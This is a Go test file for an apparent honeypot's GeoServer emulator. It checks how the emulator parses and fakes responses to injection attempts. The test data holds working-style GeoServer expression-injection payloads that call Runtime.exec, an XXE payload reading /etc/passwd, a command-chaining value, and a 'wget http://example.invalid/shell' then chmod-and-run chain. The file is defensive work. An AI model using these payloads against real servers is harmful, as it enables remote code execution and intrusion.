package geoserver

import (
	"encoding/xml"
	"net/http"
	"net/http/httptest"
	"net/url"
	"strings"
	"testing"

	"github.com/tstromberg/confuSSHion/pkg/webapp"
)

func TestRequests(t *testing.T) {
	a := New(Install{User: "geoserver"})
	expr := `exec(java.lang.Runtime.getRuntime(),'touch /tmp/canary')`
	for _, tt := range []struct{ name, method, target, body, want string }{
		{"poc", "GET", "/geoserver/topp/wfs?service=WFS&version=2.0.0&request=GetPropertyValue&typeNames=topp%3Astates&valueReference=" + url.QueryEscape(expr), "", "touch /tmp/canary"},
		{"case insensitive KVP", "GET", "/geoserver/ows?REQUEST=GetFeature&PROPERTYNAME=" + url.QueryEscape(expr), "", "touch /tmp/canary"},
		{"XML property", "POST", "/geoserver/wfs", `<wfs:GetPropertyValue xmlns:wfs="http://www.opengis.net/wfs/2.0"><wfs:Query typeNames="topp:states"/><wfs:ValueReference>` + expr + `</wfs:ValueReference></wfs:GetPropertyValue>`, "touch /tmp/canary"},
		{"XML filter", "POST", "/geoserver/wfs", `<GetFeature><Query><Filter><PropertyName>` + expr + `</PropertyName></Filter></Query></GetFeature>`, "touch /tmp/canary"},
		{"WMS filter", "GET", "/geoserver/wms?request=GetMap&CQL_FILTER=" + url.QueryEscape(expr), "", "touch /tmp/canary"},
		{"benign", "GET", "/geoserver/wfs?request=GetPropertyValue&valueReference=STATE_NAME", "", ""},
		{"unrelated", "GET", "/unrelated?request=GetFeature&propertyName=" + url.QueryEscape(expr), "", ""},
		{"bad XML", "POST", "/geoserver/wfs", `<GetFeature><PropertyName>` + expr, ""},
		{"external entity", "POST", "/geoserver/wfs", `<!DOCTYPE x [<!ENTITY e SYSTEM "file:///etc/passwd">]><GetFeature>&e;</GetFeature>`, ""},
	} {
		t.Run(tt.name, func(t *testing.T) {
			r := httptest.NewRequest(tt.method, tt.target, http.NoBody)
			got := ""
			calls := 0
			resp := a.Respond(r, []byte(tt.body), func(method, user, cmd string) (string, string) {
				calls++
				if user != "geoserver" {
					t.Errorf("user=%s", user)
				}
				got = cmd
				return "secret stdout", ""
			})
			if got != tt.want {
				t.Fatalf("command=%q want %q", got, tt.want)
			}
			if tt.want != "" && calls != 1 {
				t.Fatalf("calls=%d", calls)
			}
			if strings.Contains(string(resp.Body), "secret stdout") {
				t.Fatal("blind execution leaked output")
			}
			if strings.Contains(tt.name, "XML") || tt.want != "" {
				var v any
				if err := xml.Unmarshal(resp.Body, &v); err != nil {
					t.Errorf("invalid response XML: %v", err)
				}
			}
		})
	}
	// Local requests return the same emulation with no runner.
	a.Respond(httptest.NewRequest(http.MethodGet, "/geoserver/wfs?request=GetFeature&propertyName="+url.QueryEscape(expr), http.NoBody), nil, nil)

	// Standalone root redirects scanners to /geoserver/web/.
	root := a.Respond(httptest.NewRequest(http.MethodGet, "/", http.NoBody), nil, nil)
	if root.Status != http.StatusFound || root.Header.Get("Location") != "/geoserver/web/" {
		t.Errorf("GET / = status %d Location=%q, want 302 -> /geoserver/web/", root.Status, root.Header.Get("Location"))
	}

	// Unmatched paths return Jetty 9.4's standard HTML 404 page.
	nf := a.Respond(httptest.NewRequest(http.MethodPost, "/onvif/device_service", http.NoBody), nil, nil)
	if nf.Status != http.StatusNotFound ||
		nf.Header.Get("Cache-Control") != "must-revalidate,no-cache,no-store" ||
		!strings.Contains(string(nf.Body), "HTTP ERROR 404 Not Found") ||
		!strings.Contains(string(nf.Body), "Powered by Jetty:// 9.4.54.v20240208") {
		t.Errorf("404 response = status %d headers=%v body=%q", nf.Status, nf.Header, nf.Body)
	}

	// Missing static assets and hidden files under /geoserver/ return Jetty 404, not the welcome HTML.
	for _, target := range []string{"/geoserver/web/favicon.ico", "/geoserver/web/app.js", "/geoserver/.env"} {
		resp := a.Respond(httptest.NewRequest(http.MethodGet, target, http.NoBody), nil, nil)
		if resp.Status != http.StatusNotFound || !strings.Contains(string(resp.Body), "HTTP ERROR 404 Not Found") {
			t.Errorf("GET %s = status %d body=%q, want Jetty 404", target, resp.Status, resp.Body)
		}
	}

	// CONNECT proxy probes return Jetty 405 with a non-empty URI cell.
	connReq := httptest.NewRequest(http.MethodConnect, "http://example.invalid:443", http.NoBody)
	connReq.URL.Path = ""
	connReq.Host = "example.invalid:443"
	connResp := a.Respond(connReq, nil, nil)
	if connResp.Status != http.StatusMethodNotAllowed ||
		!strings.Contains(string(connResp.Body), "HTTP ERROR 405 Method Not Allowed") ||
		!strings.Contains(string(connResp.Body), "<td>example.invalid:443</td>") {
		t.Errorf("CONNECT = status %d body=%q, want Jetty 405 with URI", connResp.Status, connResp.Body)
	}

	// Unknown storedQuery_id (GET or POST XML) returns an OWS ExceptionReport, not 200 FeatureCollection.
	longID := strings.Repeat("A", 200)
	sqGet := a.Respond(httptest.NewRequest(http.MethodGet, "/geoserver/wfs?service=WFS&version=2.0.0&request=GetFeature&storedQuery_id="+longID, http.NoBody), nil, nil)
	if sqGet.Status != http.StatusBadRequest || !strings.Contains(string(sqGet.Body), "Unknown stored query:") {
		t.Errorf("GET unknown storedQuery_id = status %d body=%q, want 400 ExceptionReport", sqGet.Status, sqGet.Body)
	}
	sqXML := `<?xml version="1.0" encoding="UTF-8"?><wfs:GetFeature service="WFS" version="2.0.0" xmlns:wfs="http://www.opengis.net/wfs/2.0"><wfs:StoredQuery id="` + longID + `"/></wfs:GetFeature>`
	sqPost := a.Respond(httptest.NewRequest(http.MethodPost, "/geoserver/wfs", strings.NewReader(sqXML)), []byte(sqXML), nil)
	if sqPost.Status != http.StatusBadRequest || !strings.Contains(string(sqPost.Body), "Unknown stored query:") {
		t.Errorf("POST unknown StoredQuery = status %d body=%q, want 400 ExceptionReport", sqPost.Status, sqPost.Body)
	}
	// Known GetFeatureById stored query still returns 200 FeatureCollection.
	sqKnown := a.Respond(httptest.NewRequest(http.MethodGet, "/geoserver/wfs?service=WFS&version=2.0.0&request=GetFeature&storedQuery_id=urn:ogc:def:query:OGC-WFS::GetFeatureById", http.NoBody), nil, nil)
	if sqKnown.Status != http.StatusOK || !strings.Contains(string(sqKnown.Body), "FeatureCollection") {
		t.Errorf("GET known storedQuery_id = status %d body=%q, want 200 FeatureCollection", sqKnown.Status, sqKnown.Body)
	}
}

func TestCommand(t *testing.T) {
	for _, tt := range []struct{ in, want string }{
		{`exec(java.lang.Runtime.getRuntime(),'wget http://example.invalid/shell')`, `wget http://example.invalid/shell`},
		{`exec(java.lang.Runtime.getRuntime(),'chmod +x ./shell')`, `chmod +x ./shell`},
		{`exec(java.lang.Runtime.getRuntime(),'./shell')`, `./shell`},
		{`exec(java.lang.Runtime.getRuntime(),'echo a;id')`, `echo 'a;id'`},
		{`exec(java.lang.Runtime.getRuntime(),'unterminated)`, ``},
		{`STATE_NAME`, ``},
	} {
		if got := Command(tt.in); got != tt.want {
			t.Errorf("Command(%q)=%q want %q", tt.in, got, tt.want)
		}
	}
}

type otherApp struct{}

func (otherApp) Respond(_ *http.Request, _ []byte, _ webapp.Runner) webapp.Response {
	return response(200, "text/plain", "Kestra")
}

func TestSharedDefaultPort(t *testing.T) {
	a := New(Install{})
	sites := a.WithSites([]webapp.Site{{Port: 8080, App: otherApp{}}, {Port: 8081, App: otherApp{}}})
	if len(sites) != 2 {
		t.Fatalf("duplicate listener: %v", sites)
	}
	for _, tt := range []struct{ path, want string }{{"/", "Kestra"}, {"/api/v1/health", "Kestra"}, {"/geoserver/web/", "GeoServer"}, {"/geoserver", "GeoServer"}, {"/geoserver-other", "Kestra"}, {"/geoserver/wfs?request=GetCapabilities", "topp:states"}} {
		resp := sites[0].App.Respond(httptest.NewRequest(http.MethodGet, tt.path, http.NoBody), nil, nil)
		if !strings.Contains(string(resp.Body), tt.want) {
			t.Errorf("%s: %s", tt.path, resp.Body)
		}
	}
	if sites[1].Port != 8081 {
		t.Fatal("management port changed")
	}
}
